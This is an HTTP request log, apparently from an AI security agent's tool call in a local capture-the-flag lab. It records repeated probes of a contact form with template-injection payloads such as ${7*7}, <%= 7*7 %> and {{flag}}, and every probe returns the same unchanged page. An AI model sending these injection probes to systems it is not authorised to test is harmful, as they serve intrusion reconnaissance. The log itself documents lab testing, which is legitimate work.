Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1970295287.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #3 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 20ms
request #3 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

email=a%40b.c&message=%24%7B7%2A7%7D&name=tester
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2413596112.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #4 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 22ms
request #4 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 56

email=a%40b.c&message=%3C%25%3D+7%2A7+%25%3E&name=tester
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1492463085.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #5 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 14ms
request #5 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 50

email=a%40b.c&message=%7B%7Bflag%7D%7D&name=tester
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2821162818.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



--- Request #6 ---
URL: http://127.0.0.1:32889/contact.php
Path: /contact.php
HTTPS: false
Status: 200
Size: 1214 bytes
Duration: 18ms
request #6 packet (preview):
GET /contact.php HTTP/1.1
Host: 127.0.0.1:32889
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

email=a%40b.c&message=%7B%7B.%7D%7D&name=tester
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1710211378.txt
Response:
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Wed, 02 Dec 2026 06:16:58 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
X-Powered-By: PHP/7.4.33
Content-Length: 1202

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Contact</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <div class="sidebar">
        <div class="logo">
            <img src="images/logo.png" width="120" height="100">
        </div>
        <ul>
            <li><a href="/home.php">Home</a></li>
            <li><a href="/about.php">About</a></li>
            <li><a href="/contact.php">Contact</a></li>
            <li><a href="/login.php">Login</a></li>
        </ul>
    </div>
    <div class="content">
        <h1>Contact Us</h1>
                <form action="contact.php" method="post">
            <label for="name">Name:</label>
            <input type="text" id="name" name="name" required>
            
            <label for="email">Email:</label>
            <input type="email" id="email" name="email" required>
            
            <label for="message">Message:</label>
            <textarea id="message" name="message" required></textarea>
            
            <input type="submit" value="Submit">
        </form>
            </div>
</body>
</html>



=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /contact.php | 200 | 1214 | 9ms | 
2 | /contact.php | 200 | 1214 | 11ms | 
3 | /contact.php | 200 | 1214 | 20ms | 
4 | /contact.php | 200 | 1214 | 22ms | 
5 | /contact.php | 200 | 1214 | 14ms | 
6 | /contact.php | 200 | 1214 | 18ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:6]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/102_session_20261202_0b137/task_react-http12700132889i_have_admit_th-3MuEV7hI/tool_calls/15_do_http_request_contact_ssti_probe2/manifest.json)
